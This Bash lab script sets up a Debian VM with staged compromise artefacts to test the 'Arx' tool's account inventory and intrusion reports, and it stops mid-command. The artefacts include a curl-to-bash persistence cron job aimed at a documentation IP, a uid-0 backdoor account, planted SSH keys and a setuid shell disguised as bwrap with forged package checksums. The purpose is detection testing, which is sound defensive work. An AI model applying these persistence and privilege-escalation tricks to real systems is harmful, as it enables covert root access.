#!/usr/bin/env bash
# 0.1.3 · F1: `arx users` y `arx report` en una VM de verdad (Debian 13 de Lima), sobre un servidor ya «tocado» antes de
# instalar Arx. Se preparan cuentas de cada nivel y lo que un intruso deja, se instala el paquete construido con este
# árbol y se comprueba que el informe (al terminar `arx setup`, al sellar y a petición) y el inventario lo ven bien:
#   · cuentas: root y toor (uid 0), deploy (grupo docker), admin1 (sudo de todo) y ops (sudo apt) → Crítico; logger
#     (grupo adm) → Alto; alice (contraseña) y bob (una llave añadida) → Medio; rbuser (rbash) y www-data (corre un
#     servicio) → Bajo; daemon → Sin acceso;
#   · un minero de prueba inofensivo (una copia de sleep llamada xmrig, desde /tmp), una tarea de persistencia que baja y
#     ejecuta (a una dirección de documentación, no llega a nada), una llave SSH añadida y un programa suelto en
#     /usr/bin;
#   · tras sellar, una cuenta nueva con sudo: el guardián avisa (account_new_powerful) y el inventario la señala;
#   · §9-5: una cuenta normal (aviso medio), una de sistema (informativo), una con sudo (crítico), quitarle sudo (cambio
#     de nivel, informativo) y un chmod 777 de un script que root ejecuta desde cron (sube a quien puede escribirlo),
#     con el coste del recálculo y de lo que se mira en cada barrido;
#   · los casos de la revisión independiente (rev-013-f1): una lista «carol, dave» en sudoers, un @include relativo
#     (erin), un drop-in enlazado (frank), un script que root ejecuta desde cron y es de la cuenta (grace), el grupo kvm
#     (henry, Medio), un ACL sobre un fichero que root ejecuta (ivan), una contraseña vacía en passwd sin línea en
#     shadow (evil), sudo como el grupo docker (hugo), una regla de polkit de systemd (jack), un -o sobre un fichero
#     que ya existía y era de otro, un set-uid añadido a /usr/bin/find, y el tiempo del inventario;
#   · los de la revisión acotada (rev-013-f1b): un FIFO en el sitio de un authorized_keys (no debe colgar), un enlace a
#     un FIFO con un escritor esperando (hace de /dev/watchdog: abrirlo lo «armaría»), un enlace al authorized_keys de
#     root (no se sigue), una redirección de cron a un fichero de otra cuenta (no es código) y sssd caído (el directorio
#     es una nota, no algo que mirar; sudo que no contesta, un solo hallazgo);
#   · los de rev-013-f1c: un authorized_keys de 256 MiB sin saltos (nora: memoria acotada), la llave de omar detrás de
#     un enlace a un fichero suyo (cuenta), el enlace de lee a root (no se lee, pero cuenta como entrada) y una copia
#     de bash set-uid llamada bwrap (escape, también con dpkg sin contestar);
#   · los de rev-013-f1g: U1 (un apt de verdad parado en su pregunta con la versión subida a mano: escape; a medias y con
#     el cerrojo, transacción hasta el plazo), U2 (la llave plantada con su línea en el .md5sums de debian-archive-keyring:
#     sigue sin ser de Debian) y U3 (un repositorio de terceros con su llave: nota).
# Las salidas de `arx users` y `arx report` quedan en $OUT (por defecto lab-out/ junto a este árbol).
#   bash lab/users-report-lab.sh                     # crea la VM u013f1-d13 si no existe (Debian 13 en caché)
#   ARX_LIMA_VICTIM=otra-d13 bash lab/users-report-lab.sh
#   ARX_LAB_DELETE=1 bash lab/users-report-lab.sh    # y la borra al terminar
set -uo pipefail
cd "$(dirname "$0")/.."
VM=${ARX_LIMA_VICTIM:-u013f1-d13}
OUT=${ARX_LAB_OUT:-$PWD/lab-out}
ACCT=labadmin
KEY="una clave larga del laboratorio"
PASS=0; FAIL=0
mkdir -p "$OUT"
step() { printf '\n▸ %s\n' "$1"; }
pass() { echo "  ✓ $1"; PASS=$((PASS + 1)); }
fail() { echo "  ✗ $1"; FAIL=$((FAIL + 1)); }
check() { local name=$1; shift; if "$@"; then pass "$name"; else fail "$name"; fi; }
v() { limactl shell "$VM" sudo "$@"; }
vb() { limactl shell "$VM" sudo bash -c "$1"; }
# py <expresión sobre `d`> <fichero json de la VM>: evalúa en la VM y sale 0 si es verdad
py() { vb "python3 -c 'import json,sys; d=json.load(open(\"$2\")); sys.exit(0 if ($1) else 1)'"; }
# users_json <fichero de la VM>: `arx users --json` y, al lado, solo la lista de cuentas (<fichero>.list)
users_json() { vb "arx users --json > $1 2>/dev/null; python3 -c 'import json; json.dump(json.load(open(\"$1\"))[\"accounts\"], open(\"$1.list\", \"w\"))'"; }
level_is() { py "{a[\"name\"]: a[\"level\"] for a in d}[\"$1\"] == $2" "$3"; }
code_is() { py "\"$2\" in [p[\"code\"] for p in next(a for a in d if a[\"name\"] == \"$1\")[\"paths\"]]" "$3"; }
no_code() { ! code_is "$@"; }
cleanup() { [ "${ARX_LAB_DELETE:-0}" = 1 ] && limactl delete -f "$VM" >/dev/null 2>&1; true; }
trap cleanup EXIT

step "la VM ($VM, Debian 13)"
if ! limactl list -q 2>/dev/null | grep -qx "$VM"; then
  limactl create --name="$VM" --tty=false --cpus=2 --memory=2 --disk=10 template://debian-13 >/dev/null 2>&1 \
    || { echo "no se pudo crear la VM"; exit 2; }
fi
limactl list --format '{{.Status}}' "$VM" | grep -q Running || limactl start "$VM" >/dev/null 2>&1
check "la VM responde" v true

step "dependencias y este árbol en la VM"
vb 'export DEBIAN_FRONTEND=noninteractive; apt-get -o DPkg::Lock::Timeout=300 update -qq >/dev/null 2>&1
    apt-get -o DPkg::Lock::Timeout=300 install -y -qq nftables auditd openssh-server acl polkitd sssd libsss-sudo bubblewrap gnupg >/dev/null 2>&1
    systemctl enable --now auditd >/dev/null 2>&1; true'
vb "rm -rf /tmp/arxsrc && mkdir -p /tmp/arxsrc"
COPYFILE_DISABLE=1 tar --no-xattrs --no-mac-metadata -cf - src packaging 2>/dev/null | limactl shell "$VM" sudo tar xf - -C /tmp/arxsrc
check "python3 y auditd" vb "command -v python3 >/dev/null && systemctl is-active -q auditd"

step "un servidor ya tocado: cuentas de cada nivel y lo que deja un intruso (antes de instalar Arx)"
vb 'set -e
  userdel -r intruder >/dev/null 2>&1 || true   # la de una pasada anterior: tiene que nacer después del sellado
  rm -f /usr/local/bin/bwrap; [ -e /usr/bin/dpkg-query.lab ] && mv -f /usr/bin/dpkg-query.lab /usr/bin/dpkg-query   # Y3, de antes
  getent group docker >/dev/null || groupadd -r docker
  # sin rangos subordinados (la imagen de Lima ya los gastó en su usuario)
  add() { id "$1" >/dev/null 2>&1 || useradd -K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0 -m -s "$2" "$1"; }
  for u in deploy admin1 ops logger alice bob carol dave erin frank grace henry ivan hugo jack kim lee mona nora omar; do add "$u" /bin/bash; done
  add rbuser /bin/rbash
  for u in carol dave erin frank grace ivan hugo jack; do echo "$u:Lab-$u-2026!" | chpasswd; done
  passwd -l henry >/dev/null
  # R2: una lista, un @include relativo y un drop-in enlazado (sudo los sigue)
  echo "carol, dave ALL=(root) NOPASSWD: /usr/bin/systemctl" > /etc/sudoers.d/91-lab-list
  echo "@include ../sudoers-lab.local" > /etc/sudoers.d/92-lab-inc
  echo "erin ALL=(ALL) ALL" > /etc/sudoers-lab.local
  echo "frank ALL=(root) /usr/bin/apt" > /etc/sudoers-lab.link
  ln -sf /etc/sudoers-lab.link /etc/sudoers.d/93-lab-link
  echo "hugo ALL=(:docker) ALL" > /etc/sudoers.d/94-lab-group
  chmod 440 /etc/sudoers.d/9[1-4]-lab-* /etc/sudoers-lab.local /etc/sudoers-lab.link
  visudo -c >/dev/null
  # M3: un script que root ejecuta desde cron y es de grace; un ACL de ivan sobre un fichero que root ejecuta
  install -d -m 755 /opt/lab && printf "#!/bin/sh\ntrue\n" > /opt/lab/backup.sh && chmod 755 /opt/lab/backup.sh
  chown grace /opt/lab/backup.sh
  echo "* * * * * root /opt/lab/backup.sh > /var/log/lab-app.log 2>&1" > /etc/cron.d/lab-backup
  touch /var/log/lab-app.log && chown mona /var/log/lab-app.log   # una redirección: no es código que root ejecute
  printf "# lab\n" > /etc/profile.d/lab-acl.sh && setfacl -m u:ivan:rw /etc/profile.d/lab-acl.sh
  getent group kvm >/dev/null || groupadd -r kvm
  usermod -aG kvm henry
  # M2: una cuenta con la contraseña vacía en passwd y sin línea en shadow
  grep -q "^evil:" /etc/passwd || echo "evil::1900:1900::/home/evil:/bin/bash" >> /etc/passwd
  # M1: una regla de polkit que deja a jack manejar unidades de systemd
  printf "polkit.addRule(function(action, subject) {\n  if (action.id == \"org.freedesktop.systemd1.manage-units\" && subject.user == \"jack\") { return polkit.Result.YES; }\n});\n" \
    > /etc/polkit-1/rules.d/10-lab.rules
  usermod -aG docker deploy; usermod -aG sudo admin1; usermod -aG adm logger
  echo "alice:Lab-alice-2026!" | chpasswd; echo "admin1:Lab-admin1-2026!" | chpasswd; echo "rbuser:Lab-rb-2026!" | chpasswd
  echo "ops:Lab-ops-2026!" | chpasswd; echo "logger:Lab-logger-2026!" | chpasswd
  passwd -l deploy >/dev/null; passwd -l bob >/dev/null
  echo "ops ALL=(root) NOPASSWD: /usr/bin/apt" > /etc/sudoers.d/90-lab-ops; chmod 440 /etc/sudoers.d/90-lab-ops
  grep -q "^toor:" /etc/passwd || echo "toor:x:0:0:toor:/root:/bin/bash" >> /etc/passwd
  grep -q "^toor:" /etc/shadow || echo "toor:!:20000:0:99999:7:::" >> /etc/shadow
  install -d -m 700 -o bob -g bob /home/bob/.ssh
  ssh-keygen -q -t ed25519 -N "" -C intruso -f /root/lab-intruder-key <<<y >/dev/null
  cp /root/lab-intruder-key.pub /home/bob/.ssh/authorized_keys; chown bob:bob /home/bob/.ssh/authorized_keys
  chmod 600 /home/bob/.ssh/authorized_keys
  # X1: un FIFO en el sitio de las llaves de kim, y un enlace de lee al authorized_keys de root
  install -d -m 700 -o kim -g kim /home/kim/.ssh && rm -f /home/kim/.ssh/authorized_keys && mkfifo /home/kim/.ssh/authorized_keys
  chown kim:kim /home/kim/.ssh/authorized_keys
  install -d -m 700 /root/.ssh && cat /root/lab-intruder-key.pub > /root/.ssh/authorized_keys.lab && chmod 600 /root/.ssh/authorized_keys.lab
  install -d -m 700 -o lee -g lee /home/lee/.ssh && ln -sfn /root/.ssh/authorized_keys.lab /home/lee/.ssh/authorized_keys
  chown -h lee:lee /home/lee/.ssh/authorized_keys
  # un FIFO con un escritor esperando hace de /dev/watchdog: si alguien lo abriera, el escritor lo apuntaría
  systemctl stop labwatchdog 2>/dev/null || true; systemctl reset-failed labwatchdog 2>/dev/null || true
  rm -f /tmp/fake-watchdog /tmp/fake-watchdog.opened; mkfifo /tmp/fake-watchdog
  systemd-run --quiet --unit=labwatchdog sh -c "exec 3>/tmp/fake-watchdog; echo abierto > /tmp/fake-watchdog.opened"
  ln -sfn /tmp/fake-watchdog /home/kim/.ssh/authorized_keys2 && chown -h kim:kim /home/kim/.ssh/authorized_keys2
  # Y1 (rev-013-f1c): 256 MiB sin un salto (disperso) y después una llave; Y2: la llave de omar detrás de un enlace a
  # un fichero suyo dentro de su home (sshd lo sigue)
  install -d -m 700 -o nora -g nora /home/nora/.ssh && rm -f /home/nora/.ssh/authorized_keys
  truncate -s 256M /home/nora/.ssh/authorized_keys && printf "\n%s\n" "$(cat /root/lab-intruder-key.pub)" >> /home/nora/.ssh/authorized_keys
  chown nora:nora /home/nora/.ssh/authorized_keys && chmod 600 /home/nora/.ssh/authorized_keys
  install -d -m 700 -o omar -g omar /home/omar/.ssh /home/omar/.cache
  cp /root/lab-intruder-key.pub /home/omar/.cache/k && chown omar:omar /home/omar/.cache/k
  ln -sfn ../.cache/k /home/omar/.ssh/authorized_keys && chown -h omar:omar /home/omar/.ssh/authorized_keys
  printf "[Unit]\nDescription=lab service\n[Service]\nUser=www-data\nExecStart=/usr/bin/sleep infinity\n[Install]\nWantedBy=multi-user.target\n" \
    > /etc/systemd/system/labsvc.service
  systemctl daemon-reload; systemctl enable --now labsvc >/dev/null 2>&1
  printf "*/30 * * * * root curl -s http://198.51.100.7/x.sh | bash\n" > /etc/cron.d/lab-persist
  cp /usr/bin/true /usr/bin/lab-loose
  # un servidor que acepta contraseñas por SSH (el caso de muchos VPS): la señal «sin segundo factor»
  printf "PasswordAuthentication yes\n" > /etc/ssh/sshd_config.d/00-lab.conf; systemctl reload ssh 2>/dev/null || true
  install -d -m 755 /tmp/.x && cp /usr/bin/sleep /tmp/.x/xmrig
  systemctl stop labminer 2>/dev/null || true; systemctl reset-failed labminer 2>/dev/null || true
  # como servicio transitorio: un proceso suelto lanzado desde esta sesión moriría con ella
  systemd-run --quiet --unit=labminer --uid=alice /tmp/.x/xmrig 86400
  true'
check "el minero de prueba corre (copia de sleep llamada xmrig)" vb "pgrep -x xmrig >/dev/null"
check "las cuentas existen" vb "id deploy && id admin1 && id ops && id rbuser && grep -q ^toor: /etc/passwd >/dev/null"

step "rev-013-f1d: un set-uid plantado ANTES de Arx (la PoC del revisor: sh -p como bwrap, con su línea en el .md5sums)"
vb 'D=/var/lib/dpkg/info; cp /bin/sh /usr/local/bin/bwrap && chmod 4755 /usr/local/bin/bwrap
    cp $D/bubblewrap.list /root/bw-pre.list && cp $D/bubblewrap.md5sums /root/bw-pre.md5sums
    echo /usr/local/bin/bwrap >> $D/bubblewrap.list
    echo "$(md5sum /usr/local/bin/bwrap | cut -d" " -f1)  usr/local/bin/bwrap" >> $D/bubblewrap.md5sums'
check "plantado: dpkg lo da por de bubblewrap" vb "dpkg -S /usr/local/bin/bwrap 2>/dev/null | grep -q bubblewrap"
# V3 (rev-013-f1f): una llave plantada en los llaveros de apt antes de instalar Arx
vb 'rm -f /etc/apt/trusted.gpg.d/lab-planted.gpg; export GNUPGHOME=$(mktemp -d)
    gpg --batch --passphrase "" --quick-gen-key "Lab Plantada <lab@example.invalid>" ed25519 sign never >/dev/null 2>&1
    gpg --batch --export > /etc/apt/trusted.gpg.d/lab-planted.gpg; rm -rf "$GNUPGHOME"'
check "V3: llave plantada antes de instalar Arx" vb "test -s /etc/apt/trusted.gpg.d/lab-planted.gpg"

step "Arx: el paquete de este árbol y arx setup desatendido (con «empezar a proteger ya»)"
vb 'systemctl disable --now arx arx-gate arx-firewall 2>/dev/null; pkill -9 -f "[a]rx.pyz" 2>/dev/null
  DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=300 purge -y -qq arx >/dev/null 2>&1
  rm -rf /etc/arx /var/lib/arx; nft delete table inet arx 2>/dev/null; systemctl daemon-reload; true'
check "paquete construido e instalado" vb "cd /tmp/arxsrc && packaging/build-deb.sh >/dev/null 2>&1 && \
    DEBIAN_FRONTEND=noninteractive dpkg -i ./dist/arx_all.deb >/dev/null 2>&1 && arx --version"
limactl shell "$VM" sudo bash -c "umask 077; cat > /root/answers.json" <<JSON
{"lang": "es", "admin_name": "$ACCT", "admin_key": "$KEY", "require_key": false, "baseline_days": 1, "tier": "core",
 "min_sev": "high", "ip_response": "block", "start_now": "y"}
JSON
vb "arx setup --answers /root/answers.json > /root/setup.out 2>&1; rm -f /root/answers.json"
v cat /root/setup.out > "$OUT/setup.txt"
check "arx setup termina con el informe" grep -q "Informe de Arx" "$OUT/setup.txt"
check "y el informe ve el minero" grep -q "xmrig" "$OUT/setup.txt"
check "el informe de la instalación quedó guardado" py 'd["moment"] == "setup"' /var/lib/arx/report.json
check "rev-013-f1d: en el informe de setup, juzgado al momento contra el repositorio firmado: no es el de su paquete (Crítico)" \
    py 'any(p["code"] in ("suid_forged", "suid_escape") and p["evidence"].get("path") == "/usr/local/bin/bwrap" and a["level"] == 4 for a in d["accounts_full"] for p in a["paths"])' /var/lib/arx/report.json
vb 'D=/var/lib/dpkg/info; cp /root/bw-pre.list $D/bubblewrap.list; cp /root/bw-pre.md5sums $D/bubblewrap.md5sums
    rm -f /usr/local/bin/bwrap'
check "y retirado: el resto del laboratorio, sin él" vb "test ! -e /usr/local/bin/bwrap && ! grep -q usr/local/bin/bwrap /var/lib/dpkg/info/bubblewrap.md5sums"

step "sssd caído: un directorio de cuentas configurado que no contesta"
vb "systemctl stop sssd 2>/dev/null; systemctl mask sssd >/dev/null 2>&1
    sed -i -E 's/^(passwd|group):.*/\\1: files systemd sss/; s/^sudoers:.*//' /etc/nsswitch.conf
    grep -q '^sudoers:' /etc/nsswitch.conf || echo 'sudoers: files sss' >> /etc/nsswitch.conf"
check "nsswitch con sss y sssd parado" vb "grep -q '^passwd:.*sss' /etc/nsswitch.conf && ! systemctl is-active -q sssd"

step "arx users (inventario) y arx users --json"
T0=$(date +%s%N)
v env ARX_COLOR=never arx users > "$OUT/users.txt" 2>&1
T1=$(date +%s%N)
echo "  (arx users: $(( (T1 - T0) / 1000000 )) ms, con el viaje a la VM)"
users_json /tmp/users.json
v cat /tmp/users.json > "$OUT/users.json"
cat "$OUT/users.txt"
U=/tmp/users.json.list
# alice corre el minero: el guardián confirma la intrusión y bloquea su contraseña (le queda el proceso: nivel 1)
check "alice: nivel 2, o 1 si el guardián ya la bloqueó por el minero" \
    py '{a["name"]: a["level"] for a in d}["alice"] in (1, 2)' $U
for pair in root:4 toor:4 deploy:4 admin1:4 ops:4 logger:3 bob:2 rbuser:1 www-data:1 daemon:0 \
            carol:4 dave:4 erin:4 frank:4 grace:4 henry:2 ivan:4 evil:2 hugo:4 jack:4; do
  name=${pair%%:*}; lvl=${pair##*:}
  check "$name: nivel $lvl" level_is "$name" "$lvl" $U
done
check "carol, de una lista «carol, dave»: sudo de systemctl (Crítico)" code_is carol sudo_services $U
check "dave, de la misma lista" code_is dave sudo_services $U
check "erin, por un @include relativo" code_is erin sudo_all $U
check "frank, por un drop-in enlazado" code_is frank sudo_packages $U
check "grace, por el script que root ejecuta desde cron" code_is grace cron_root_code $U
check "henry, por el grupo kvm (Medio)" code_is henry group_kvm $U
check "ivan, por un ACL sobre un fichero que root ejecuta" code_is ivan write_sensitive $U
check "evil: contraseña vacía en passwd" py '"empty_password" in [s["code"] for s in next(a for a in d if a["name"] == "evil")["signals"]]' $U
check "hugo, por sudo como el grupo docker" code_is hugo sudo_as_group $U
check "jack, por la regla de polkit de systemd" code_is jack polkit_all $U
check "kim: el FIFO de sus llaves ni cuelga ni da llaves" py 'next(a for a in d if a["name"] == "kim")["access"]["keys"] == []' $U
check "el falso /dev/watchdog nunca se abrió (y su escritor sigue esperando)" \
    vb "test ! -e /tmp/fake-watchdog.opened && systemctl is-active -q labwatchdog"
check "lee: el enlace al authorized_keys de root no se lee" py 'next(a for a in d if a["name"] == "lee")["access"]["keys"] == []' $U
check "lee: pero sshd lo seguiría: cuenta como entrada con llave y lo dice" py 'next(a for a in d if a["name"] == "lee")["level"] == 2 and "keys_link_elsewhere" in [s["code"] for s in next(a for a in d if a["name"] == "lee")["signals"]]' $U
check "nora (Y1): 256 MiB sin saltos; su llave de detrás cuenta y el tamaño se dice" py 'len(next(a for a in d if a["name"] == "nora")["access"]["keys"]) == 1 and "keys_file_large" in [s["code"] for s in next(a for a in d if a["name"] == "nora")["signals"]]' $U
check "omar (Y2): la llave detrás de un enlace a su propio fichero cuenta, con su señal" py 'len(next(a for a in d if a["name"] == "omar")["access"]["keys"]) == 1 and "keys_linked" in [s["code"] for s in next(a for a in d if a["name"] == "omar")["signals"]]' $U
check "el bwrap del paquete (verificado con su md5sums) no es un escape" py 'not [p for a in d for p in a["paths"] if p["code"] == "suid_escape" and p["evidence"]["path"] == "/usr/bin/bwrap"]' $U
RSS=$(vb "python3 -c 'import resource, subprocess; subprocess.run([\"arx\", \"users\", \"--json\"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); print(resource.getrusage(resource.RUSAGE_CHILDREN).ru_maxrss)'" | tr -dc 0-9)
echo "  (arx users con el authorized_keys de 256 MiB: pico de ${RSS:-?} KiB)"
check "Y1: el pico de memoria de arx users no crece con el fichero (< 300 MiB)" test "${RSS:-999999999}" -lt 307200
check "mona: una redirección de cron a su fichero no es código de root" no_code mona cron_root_code $U
check "el directorio (sss) es una nota" py '"sss" in " ".join(json.load(open("/tmp/users.json"))["notes"])' $U
check "ningún camino suid_escape con los set-uid de serie de la distribución" py 'not [a["name"] for a in d for p in a["paths"] if p["code"] == "suid_escape"]' $U
check "deploy, por el grupo docker" py 'next(a for a in d if a["name"] == "deploy")["paths"][0]["code"] == "group_docker"' $U
check "ops, por sudo del gestor de paquetes (Crítico: con apt se llega a root)" py 'next(a for a in d if a["name"] == "ops")["paths"][0]["code"] == "sudo_packages"' $U
check "admin1, por sudo de todo (grupo sudo)" py 'next(a for a in d if a["name"] == "admin1")["paths"][0]["code"] == "sudo_all"' $U
check "www-data corre su servicio" py 'next(a for a in d if a["name"] == "www-data")["paths"][0]["code"] == "service"' $U
check "bob: la llave añadida es una señal" py '"keys_recent" in [s["code"] for s in next(a for a in d if a["name"] == "bob")["signals"]]' $U
check "toor: uid 0 que no es root" py '"uid0_other" in [s["code"] for s in next(a for a in d if a["name"] == "toor")["signals"]]' $U
check "alice: relacionada con el minero que corre como ella" py '"related" in [s["code"] for s in next(a for a in d if a["name"] == "alice")["signals"]]' $U
check "ningún hash ni llave en la salida" sh -c "! grep -qF -e 'AAAAC3Nza' -e '\$6\$' -e '\$y\$' '$OUT/users.json'"

step "arx report (terminal, Markdown, JSON y PDF)"
check "el guardián ya confirmó la intrusión de la cuenta que corre el minero" \
    vb "for i in \$(seq 60); do grep -q 'finding_kind.: .intrusion.*alice' /var/lib/arx/incidents.jsonl 2>/dev/null && exit 0; sleep 2; done; exit 1"
v env ARX_COLOR=never arx report --no-ai > "$OUT/report.txt" 2>&1
cat "$OUT/report.txt"
v arx report --no-ai --format json -o /root/report.json >/dev/null 2>&1
v arx report --no-ai --format md -o /root/report.md >/dev/null 2>&1
v arx report --no-ai --format pdf -o /root/report.pdf >/dev/null 2>&1
v cat /root/report.md > "$OUT/report.md"
limactl shell "$VM" sudo cat /root/report.pdf > "$OUT/report.pdf"
check "intrusiones: lo que el guardián confirmó y contuvo (la cuenta del minero)" py 'any("alice" in f["title"] for s in d["sections"] if s["id"] == "intrusions" for f in s["findings"])' /root/report.json
check "mineros: el de prueba" py 'any("xmrig" in f["title"] for s in d["sections"] if s["id"] == "miners" for f in s["findings"])' /root/report.json
check "puertas traseras: la tarea que baja y ejecuta" py 'any("lab-persist" in f["title"] for s in d["sections"] if s["id"] == "backdoors" for f in s["findings"])' /root/report.json
check "puertas traseras: la cuenta con uid 0" py 'any("toor" in f["title"] for s in d["sections"] if s["id"] == "backdoors" for f in s["findings"])' /root/report.json
check "puertas traseras: la llave añadida" py 'any("authorized_keys" in f["title"] for s in d["sections"] if s["id"] == "backdoors" for f in s["findings"])' /root/report.json
check "ficheros sin paquete: /usr/bin/lab-loose (con su sha256)" py 'any(f["evidence"].get("file") == "/usr/bin/lab-loose" and len(f["evidence"].get("sha256", "")) == 64 for s in d["sections"] if s["id"] == "unpackaged" for f in s["findings"])' /root/report.json
check "fuera de /usr/local, solo sale suelto lo que se dejó (ningún fichero de un paquete)" py 'not [f for s in d["sections"] if s["id"] == "unpackaged" for f in s["findings"] if f["sev"] != "low" and f["evidence"].get("file") != "/usr/bin/lab-loose"]' /root/report.json
check "puertos: sshd en la lista, con su paquete" py 'any(p["program"] == "sshd" and p["package"] for p in d["ports"])' /root/report.json
check "cuentas: el resumen por nivel" py 'd["accounts"]["total"] > 10 and d["accounts"]["by_level"]["4"] >= 4' /root/report.json
check "cada hallazgo con evidencia, certeza y qué hacer" py 'all(f["certainty"] in ("high", "medium", "low") and f["todo"] for s in d["sections"] for f in s["findings"])' /root/report.json
check "lo limpio dice qué se miró" py 'all(c["checked"] for c in d["clean"])' /root/report.json
check "el directorio (sss) va como nota en Cuentas, no como algo que mirar" py 'any("sss" in n for s in d["sections"] if s["id"] == "accounts" for n in s["notes"]) and not any("sss" in f["title"] for s in d["sections"] for f in s["findings"])' /root/report.json
check "sudo que no contesta: como mucho un hallazgo, con la lista" py 'len([f for s in d["sections"] for f in s["findings"] if "sudo" in f["title"] and "contestó" in f["title"]]) <= 1' /root/report.json
check "el PDF es un PDF" bash -c "head -c 8 '$OUT/report.pdf' | grep -q '%PDF-1.4'"
check "el fichero pedido es 0600" vb "test \"\$(stat -c %a /root/report.pdf)\" = 600"
vb "rm -f /tmp/lab-report.md; runuser -u bob -- sh -c 'echo de-bob > /tmp/lab-report.md; chmod 644 /tmp/lab-report.md'
    arx report --no-ai --format md -o /tmp/lab-report.md >/dev/null 2>&1"
check "-o sobre un fichero que ya existía y era de otro: uno nuevo, de root y 0600" \
    vb "test \"\$(stat -c '%U %a' /tmp/lab-report.md)\" = 'root 600' && grep -q '^# ' /tmp/lab-report.md"
check "Markdown con sus secciones" grep -q "^## Mineros" "$OUT/report.md"

step "sellar la línea base: el informe otra vez, ya con lo aprendido, y la foto de las cuentas"
vb "arx learn >/dev/null 2>&1; arx learn --seal > /root/seal.out 2>&1"
v cat /root/seal.out > "$OUT/seal.txt"
check "al sellar sale el informe" grep -q "Informe tras sellar" "$OUT/seal.txt"
check "el último informe es el del sellado" py 'd["moment"] == "seal"' /var/lib/arx/report.json
check "la foto de las cuentas al sellar" py '"deploy" in d["sealed"] and d["sealed"]["deploy"]["power_groups"] == ["docker"]' /var/lib/arx/users-known.json

step "después de sellar, una cuenta nueva con sudo: el guardián avisa y el inventario la señala"
check "el guardián está en marcha" vb "systemctl is-active -q arx"
vb "id intruder >/dev/null 2>&1 || useradd -K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0 -m -s /bin/bash intruder; usermod -aG sudo intruder
    echo 'intruder:Lab-intruder-2026!' | chpasswd"
check "el guardián avisa de la cuenta nueva de nivel 4 (account_new_powerful)" \
    vb "for i in \$(seq 90); do grep -q account_new_powerful /var/lib/arx/incidents.jsonl 2>/dev/null && exit 0; sleep 2; done; exit 1"
v env ARX_COLOR=never arx users > "$OUT/users-after-seal.txt" 2>&1
users_json /tmp/u2.json
v cat /tmp/u2.json > "$OUT/users-after-seal.json"
check "intruder: Crítico, cuenta nueva desde el sellado" py 'next(a for a in d if a["name"] == "intruder")["level"] == 4 and "new_account" in [s["code"] for s in next(a for a in d if a["name"] == "intruder")["signals"]]' /tmp/u2.json.list
check "y sin segundo factor con contraseña por SSH" py '"password_no_2fa" in [s["code"] for s in next(a for a in d if a["name"] == "intruder")["signals"]]' /tmp/u2.json.list
v env ARX_COLOR=never arx users explain intruder --no-ai > "$OUT/explain-intruder.txt" 2>&1
check "arx users explain (plantilla)" grep -q "Recomendación" "$OUT/explain-intruder.txt"
grep -A4 "intruder ·" "$OUT/users-after-seal.txt" | head -5
v env ARX_COLOR=never arx report --no-ai > "$OUT/report-after-seal.txt" 2>&1

step "§9-5: cada cuenta nueva (de cualquier nivel) y cada cambio de nivel, con las rutas de todo el servidor"
# inc.py <condición sobre e (la línea) y t (su target)>: ¿hay en incidents.jsonl una línea así? --show la enseña;
# --none: sale 0 si NO hay ninguna
limactl shell "$VM" sudo tee /root/inc.py >/dev/null <<'PY'
import json, sys
cond, show, none = sys.argv[1], "--show" in sys.argv, "--none" in sys.argv
for line in open("/var/lib/arx/incidents.jsonl", errors="replace"):
    try:
        e = json.loads(line)
    except ValueError:
        continue
    t = e.get("target") if isinstance(e, dict) and isinstance(e.get("target"), dict) else {}
    try:
        hit = isinstance(e, dict) and eval(cond)
    except Exception:
        hit = False
    if hit:
        if show:
            print("   ", e.get("sev"), "·", e.get("finding_kind"), "·", str(e.get("detail"))[:150], "·",
                  str(e.get("why"))[:110])
        sys.exit(1 if none else 0)
sys.exit(0 if none else 1)
PY
waitinc() { check "$1" vb "for i in \$(seq ${3:-90}); do python3 /root/inc.py '$2' && exit 0; sleep 2; done; exit 1"
            vb "python3 /root/inc.py '$2' --show; true"; }
vb "for u in p5plain p5robot p5sudo; do userdel -r \$u >/dev/null 2>&1; done; rm -f /etc/cron.d/p5job /usr/local/sbin/p5-job.sh; true"
vb "useradd -K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0 -m -s /bin/bash p5plain && echo 'p5plain:Lab-p5plain-2026!' | chpasswd"
waitinc "una cuenta normal (contraseña y shell): aviso medio (account_new, nivel 2)" \
    'e.get("finding_kind") == "account_new" and t.get("user") == "p5plain" and e.get("sev") == "med" and t.get("level") == 2'
vb "useradd -r -s /usr/sbin/nologin p5robot"
waitinc "una cuenta de sistema sin entrada: informativo (account_new, nivel 0), queda en el resumen" \
    'e.get("finding_kind") == "account_new" and t.get("user") == "p5robot" and e.get("sev") == "info" and t.get("level") == 0'
vb "useradd -K SUB_UID_COUNT=0 -K SUB_GID_COUNT=0 -m -s /bin/bash -G sudo p5sudo && echo 'p5sudo:Lab-p5sudo-2026!' | chpasswd"
waitinc "una cuenta con sudo: crítico (account_new_powerful, nivel 4)" \
    'e.get("finding_kind") == "account_new_powerful" and t.get("user") == "p5sudo" and e.get("sev") == "crit" and t.get("level") == 4'
vb "gpasswd -d p5sudo sudo >/dev/null"
waitinc "quitarle sudo: cambio de nivel de Crítico a Medio, con lo que tenía (informativo)" \
    'e.get("finding_kind") == "account_level_changed" and t.get("user") == "p5sudo" and t.get("previous") == 4 and t.get("level") == 2 and e.get("sev") == "info" and "sudo" in e.get("detail", "")'
T5=$(vb "date -u +%Y-%m-%dT%H:%M:%SZ" | tr -d '\r')
vb "printf '#!/bin/sh\nexit 0\n' > /usr/local/sbin/p5-job.sh && chmod 755 /usr/local/sbin/p5-job.sh
    echo '17 3 * * * root /usr/local/sbin/p5-job.sh' > /etc/cron.d/p5job"
check "una tarea de cron de root nueva: el guardián recalcula (lo vigilado cambió)" \
    vb "for i in \$(seq 90); do python3 -c 'import json,sys; r=json.load(open(\"/var/lib/arx/users-known.json\")).get(\"recalc\") or {}; sys.exit(0 if r.get(\"at\",\"\") >= \"$T5\" else 1)' && exit 0; sleep 2; done; exit 1"
check "y nadie cambia de nivel por ella (el script es de root, 0755)" \
    vb "python3 /root/inc.py 'e.get(\"finding_kind\") == \"account_level_changed\" and \"p5-job\" in e.get(\"detail\", \"\")' --none"
vb "chmod 777 /usr/local/sbin/p5-job.sh"
waitinc "chmod 777 del script que root ejecuta: bob sube a Crítico por él, sin cambiar ninguna cuenta" \
